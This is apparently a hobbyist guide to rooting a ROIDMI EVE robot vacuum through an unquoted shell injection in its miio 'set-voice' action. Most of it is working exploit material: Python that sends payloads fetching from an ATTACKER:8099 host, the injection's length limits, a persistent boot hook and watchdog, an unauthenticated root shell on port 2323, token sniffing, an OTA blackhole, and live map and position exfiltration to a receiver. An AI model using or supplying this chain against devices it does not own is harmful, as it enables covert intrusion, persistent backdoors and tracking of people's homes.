# ROIDMI EVE Smart Sweeper — Root Access & Service Mode Guide

**Document PN:** RV-EVE-SVC-001 · **Rev:** 1.0 · **Firmware:** 1.1.0_2404
**Applies to:** ROIDMI EVE (roidmi.vacuum.v60), all hardware revisions (RK3308 "Sweeper" board, kernel 4.4.143 aarch64)

---

## 1. Overview

The ROIDMI EVE runs a full Linux system (build 2020-07, squashfs root) with a
complete busybox toolchain and a dropbear SSH server **already compiled into
the firmware** — it is simply never started. This guide turns the vacuum into
a fully offline, root-accessible device:

| Capability | Result |
|---|---|
| Root SSH (dropbear, key auth) | `:22` |
| Raw root shell (busybox inetd, no auth) | `:2323` |
| Vendor cloud (OTA, FDS telemetry) | DNS-blackholed, dead |
| LAN miio control | untouched, works |
| Persistence | survives reboot, self-healing watchdog |
| Cleaning maps | readable/extractable over SSH |

No soldering, no serial console, no firmware flash. Everything is delivered
through the Mi Home LAN protocol (miio) using the factory `set-voice` action.

## 2. Prerequisites

- Robot and PC on the same LAN (IPv4, robot reachable).
- Python 3 + `python-miio` (0.5.x): `pip install python-miio==0.5.12`
- `ssh-keygen` (an RSA 2048 client key; dropbear 2017.75 on the robot does not
  speak rsa-sha2 or ed25519 client keys).

### 2.1 Talking to the robot (miio)

The robot speaks the Mi Home **miio** protocol on **UDP 54321** — encrypted
with the device token, no cloud needed. That single token is the only secret
you need; with it you control the vacuum and fire the jailbreak action.

**Getting the token** (pick whichever applies):

- Mi Home app → device → settings (pencil, top-right) → about the lamp/lan
  control, or export via a Mi Home token-extractor (the token is stable and
  survives account re-pairing; it only changes on a full device reset).
- Sniff it: the token travels in cleartext inside the miio hello on UDP 5432
  during first pairing — `tcpdump -i any udp port 5432` while the robot joins
  WiFi.
- If you already have a rooted Mi Home account dump / miIO cloud API access,
  the token is per-device under `did`/`token`.

**Direct connection** (no cloud, LAN only):

```python
from miio import Device
dev = Device("<ROBOT_IP>", "<32-hex-token>", timeout=8)

# state: 8.1 errors, 8.2 state, 8.26 current voice
dev.send("get_properties", [
    {"did": "8-1",  "siid": 8, "piid": 1},
    {"did": "8-2",  "siid": 8, "piid": 2},
    {"did": "8-26", "siid": 8, "piid": 26},
])

# the jailbreak vector — action siid=8 aiid=12 (set-voice)
import base64, json
arg = json.dumps({"Url": base64.b64encode(b"http://ATTACKER:8099/vp/").decode(),
                  "Name": "pwn;..."}, separators=(",", ":"))
dev.send("action", {"did": "call-8-12", "siid": 8, "aiid": 12,
                    "in": [{"piid": 27, "value": arg}]})
```

`pwn.py` wraps all of this; you normally only hand it the IP and a
`--token-file` containing the 32-hex token.

## 3. One-shot jailbreak

```bash
python3 pwn.py --robot <ROBOT_IP> --token-file <token.txt>
```

The script:

1. Discovers the robot's gateway (becomes the DNS forwarder).
2. Serves a voice-pack tarball + the SSH pubkey over HTTP on port 8099.
3. Fires `set-voice` (miio action siid=8 aiid=12) payloads that:
   - generate the dropbear host key (`/oem/bin/dropbear_key`),
   - install `authorized_keys` (fetched by the robot from the running server),
   - extract the watchdog + dnsmasq config + boot hook from the pack to `/oem/bin`,
   - append the boot hook to `/data/bin/parse_json.sh`,
   - start the watchdog (which brings up SSH, inetd and dnsmasq within 10 s),
   - restore the factory voice pack (`girl_en`) and clean up.
4. Verifies SSH and prints the access commands.

Re-running is safe (idempotent). Expect ~5–15 minutes: the robot processes
one voice action every ~30 s (see §7.1).

## 4. Access

```bash
# SSH — the flags are mandatory (dropbear 2017.75 = SHA-1 ssh-rsa only)
ssh -i ~/.ssh/roidmi_rsa \
    -o HostKeyAlgorithms=ssh-rsa -o PubkeyAcceptedAlgorithms=ssh-rsa \
    root@<ROBOT_IP>

# Raw root shell, zero auth (LAN only!)
telnet <ROBOT_IP> 2323
```

What you get: `uid=0`, full busybox (vi, tar, curl, dnsmasq, crond, tftp...),
read/write access to `/oem` (persistent ext2, 20 MB) and `/userdata`
(persistent ext2, 24 MB). `/` is read-only squashfs.

## 5. Vendor cloud kill (OTA block)

A local dnsmasq (`127.0.0.1:53`, started by the watchdog) blackholes:

- `*.mi.com` (incl. `sg.ots.io.mi.com` — the OTA/FDS endpoint)
- `*.xiaomi.com`, `*.ots.io`, `*.miwifi.com`

Everything else forwards to the router. `/etc/resolv.conf` →
`/userdata/resolv.conf` is repointed at it, and `nohook resolv.conf` is
patched into `/data/bin/dhcpcd_daemon` so DHCP never reverts it. The kernel
has no netfilter modules, so this is DNS-level, not firewall-level.

Consequences: no OTA ever again (firmware stays 1.1.0_2404 forever), no FDS
telemetry. Map sync (Alibaba OSS) is a different domain and keeps working —
if you want that dead too, add its domain to `/oem/bin/roidmi-dnsmasq.conf`
and restart dnsmasq.

## 6. Persistence

`/data/bin/parse_json.sh` (persistent ext2; sourced as root at every boot by
`user_start.sh`, and by `run.sh`/`miio_start.sh` — hence idempotence guards)
ends with a one-line hook that launches:

`/oem/bin/roidmi-watchdog.sh` — loops every 10 s and (re)starts:

- busybox inetd on `:2323` (`sh -i` as root),
- dropbear on `:22` (host key `/oem/bin/dropbear_key`,
  keys at `/root/.ssh/authorized_keys` via a bind-mount of `/oem/root`,
  mirrored at `/userdata/.ssh/authorized_keys`),
- dnsmasq (OTA blackhole).

Killing any of the three by hand: it is back within 10 s (tested). Reboot the
robot with `sync; busybox reboot -f` (the `reboot` in PATH is a dangling
systemctl symlink). Back up in ~20–30 s.

Authorized keys live in two places because `/` is read-only:
`/oem/root/.ssh/authorized_keys` (bind-mounted over `/root`) and
`/userdata/.ssh/authorized_keys`. Keep both in sync when rotating keys.

## 7. The injection mechanics (for the curious)

### 7.1 The vector

miio action `siid=8, aiid=12` (`set-voice`), param:

```json
{"Url": "<base64 of http://ATTACKER:8099/vp/>", "Name": "<payload>"}
```

The robot curls `<Url><Name>`, saves the response as
`/userdata/cfg/music/<Name-up-to-first-semicolon>`, then runs as root:

```
rm -rf /tmp/music//* && tar -zxf /userdata/cfg/music/<NAME> -C /tmp/music && cp /tmp/music/Q001.mp3 /userdata/cfg/music/sys/
```

`<NAME>` is embedded **unquoted** → `;` shell injection.

### 7.2 The 256-character rule

The command string above is built into a ~256-byte buffer and **truncated**.
`<NAME>` starts at char 53, so only ~203 chars of Name survive. Everything
you need must fit, and the payload must be arranged so truncation is harmless:

- **Marker echo first.** The readback channel (§7.3) is confirmed with a
  marker written in the first ~60 chars of the Name.
- **Trailing `#`.** End every Name with `;#` — it comments out the vendor's
  ` && tar ... && cp Q001.mp3 ...` tail, which (a) would otherwise overwrite
  the real factory voice in `sys/` with whatever is in your pack, and
  (b) lands mid-token when truncated anyway.
- **Raw spaces are fine** (pwn.py uses them everywhere). The robot's download
  GET embeds the whole Name in the URL, spaces and all — a strict HTTP server
  400s on that, so serve the pack with a lenient request-line parser (take
  everything between `GET ` and the trailing ` HTTP/1.1` as the path). Clean
  GETs matter: they're what puts the pack on disk for `tar -C /` extraction.
  Python gotcha: `BaseHTTPRequestHandler.handle_one_request()` pre-reads the
  request line into `self.raw_requestline` — read that field, don't
  `readline()` again in your `parse_request()` override, or you parse the
  first *header* as the request line.
  (`${IFS}`-as-space-substitution also works if you'd rather not touch the
  server, but it burns ~4 bytes per space against the 203-char budget.)
- Raw single quotes are fine; a backslash before `>` silently kills the
  whole command segment.
- The whole miio action packet must stay under ~1280 bytes.

### 7.3 The readback channel

Property **8.30** (`siid=8, piid=30`) returns the first 1024 bytes of
`/tmp/Run/CacheData/voice.conf` (`file not exist !!!` if absent). Injected
commands write their output there: `echo ==DONE==> /tmp/Run/CacheData/voice.conf`.
Property 8.26 echoes `voip_cur` from `/userdata/cfg/music_cfg` and doubles as
a health check: `__voice_fault` means the voice apply handler is wedged (§7.1
of the troubleshooting).

### 7.4 Queue behaviour

The robot processes set-voice actions **one at a time, slowly**. Burst-firing
overflows the queue: the apply handler faults (`8.26` → `__voice_fault`) and
stops processing until it drains (~30–60 s). Pace fires ≥25 s apart and poll
the readback up to 180 s per step — that is what pwn.py does.

**The pack server must be LISTENING when you fire.** The handler downloads
`<Url><Name>` first; if that connection is refused it aborts the whole apply
silently — no marker, no error, action still ACKs with `code 0`. A 404 from
the server is fine (the handler only needs *a* response). This is the #1
cause of "the queue died": it usually didn't, your server just isn't up.

Two more handler quirks, both verified:

- After every apply the handler rewrites `/userdata/cfg/music_cfg` with
  `voip_cur` = **the entire Name string** (semicolons and all). The resulting
  garbage is harmless — the queue keeps working with it. Don't bother writing
  music_cfg from your payload; it gets overwritten anyway.
- Applying a voice package can **delete the previously applied package file**
  from `/userdata/cfg/music/`. The factory copy in `default/` and the played
  voice `sys/Q001.mp3` survive; just re-`cp` from `default/` if needed.

If the voice queue is truly wedged (markers stop landing even with the server
up), restart the miio daemon over SSH: `kill $(ps | grep network_proxy | grep
-v grep | awk '{print $1}')` — the vendor supervisor respawns it within
seconds and the queue comes back fresh. The legacy miio method `reboot`
(`dev.send("reboot")`) also just restarts network_proxy (it ACKs with
`user ack timeout` while doing so); for a full robot reboot use
`sync; busybox reboot -f` over SSH.

## 8. Maps

The cleaning map lives in tmpfs and is rebuilt from the last clean:

```
/tmp/Run/LastRecord/
├── Grid.map        # occupancy grid (~350 KB)
├── Binary.map      # binary map
├── AreaSetting     # room/zone settings (JSON)
├── CleanInfo.json  # clean stats
├── path_map, segMapFram, PathAndPos, ...
```

It persists across reboots (restored at boot; mtimes preserved). Extract:

```bash
ssh <flags> root@<ROBOT_IP> 'cd /tmp/Run/LastRecord && tar czf - .' > map.tar.gz
```

`/tmp/Run/BackUpMap/` is the vendor's backup slot (empty by default).
`save_backup_map.sh` / `load_backup_map.sh` in `/tmp/AppRom` show the
tar/gz format if you want to feed maps back in.

## 9. Troubleshooting

### 9.1 `__voice_fault` on property 8.26

`music_cfg` keeps the literal value `__voice_fault` after any failed apply,
and the 8.26 getter just echoes the file — so this value is **stale and
cosmetic**. Actions keep processing normally with it set (verified). Ignore
it; judge the pipeline by the 8.30 readback instead. What actually blocks
processing is queue backlog from burst-firing: pace fires ≥25 s apart.

### 9.2 No SSH after reboot

1. `ping` the robot; check `:2323` (inetd has no auth — if that works, SSH
   is a dropbear problem, not a hook problem).
2. Via inetd: `cat /tmp/dropbear.err`, `ps | grep -E 'dropbear|watchdog'`.
3. Suspect the storage before the script: this unit's mmc0 re-inits its bus
   every ~52 s (aging eMMC); `/oem` briefly goes ENOENT under load. If the
   watchdog ever fails to start at boot, check `dmesg | grep mmc` first.
4. Nuclear: re-run pwn.py (miio survives everything except a dead robot).

### 9.3 DNS dead (no name resolution on the robot)

dnsmasq died and the watchdog didn't restart it (check §9.2). Quick fix via
inetd: `/usr/sbin/dnsmasq -C /oem/bin/roidmi-dnsmasq.conf &`. Emergency
fallback: `printf 'search lan\nnameserver <GATEWAY_IP>\n' > /userdata/resolv.conf`.

### 9.4 Storage budget

`/oem` has ~20 MB total (~7 MB free on a used unit), `/userdata` ~24 MB.
The whole jailbreak footprint is < 100 KB (watchdog, dnsmasq conf, hook,
host key, keys). Voice packs are the only real consumers — the test packs
used during exploitation are ~0.5–2 KB each; delete them when done
(`rm /userdata/cfg/music/<packname>`). Keep `/tmp` (120 MB tmpfs) out of
persistent storage plans; it wipes on reboot.

## 10. Map + position tracking

The robot pushes its cleaning map and traveled path to a receiver whenever
the map data changes (checked every 3 s via md5 of `Grid.map`,
`PathAndPos`, `CleanInfo.json` — so updates flow live during a clean and a
final snapshot lands when it docks).

**Receiver**: any small HTTP listener on port **30887** (the reference one is
a ~70-line Python stdlib server, deployable anywhere on the LAN — k3s
StatefulSet, bare host, whatever). Snapshots are stored on disk under a
data directory of your choice. API:

```
POST /map   body = tar.gz of /tmp/Run/LastRecord   -> maps/<UTC ts>.tar.gz (keep 1500)
POST /pos   body = raw PathAndPos                  -> pos/<UTC ts>.bin   (keep 4000)
GET /       JSON index of the last 20 of each
GET /map/   latest map tar.gz
GET /pos/   latest PathAndPos
```

`PathAndPos` is the traveled path as packed little-endian coordinate records
(the app's live map is the same data + `Grid.map`); the robot's current
position is its last record. `Charger` holds the dock pose. The vendor's own
live sync pushes the same data to Alibaba OSS via FDS-signed URLs — this
tracker replaces that with a plain LAN HTTP push.

**Pusher** (robot): `/oem/bin/roidmi-tracker.sh`, launched and kept alive by
the watchdog (ships inside the pwn.py pack; `SRV` points at the receiver).
Storage on the receiver: ~0.4 MB per map snapshot; 1500 maps ≈ 600 MB.

## 11. Factory restore

```bash
# remove the jailbreak
rm /oem/bin/roidmi-watchdog.sh /oem/bin/roidmi-tracker.sh \
   /oem/bin/roidmi-dnsmasq.conf /oem/bin/pj.hook \
   /oem/bin/dropbear_key /oem/root/.ssh/authorized_keys /userdata/.ssh/authorized_keys
head -c 311 /data/bin/parse_json.sh > /tmp/pj && cat /tmp/pj > /data/bin/parse_json.sh
# undo the dhcpcd nohook patch
sed -i '/nohook resolv.conf/d' /data/bin/dhcpcd_daemon
printf 'search lan\nnameserver <GATEWAY_IP>\n' > /userdata/resolv.conf
printf '{"voip_cur" : "girl_en"}' > /userdata/cfg/music_cfg
sync; busybox reboot -f
```

(311 = byte length of the stock `parse_json.sh` on fw 1.1.0_2404.)

---

*Tested end-to-end on unit 30:49:50:XX:XX:XX (fw 1.1.0_2404), 2026-12-23:
fresh jailbreak via pwn.py, reboot persistence (x5), watchdog kill/respawn,
OTA blackhole, map extraction, factory voice intact.*
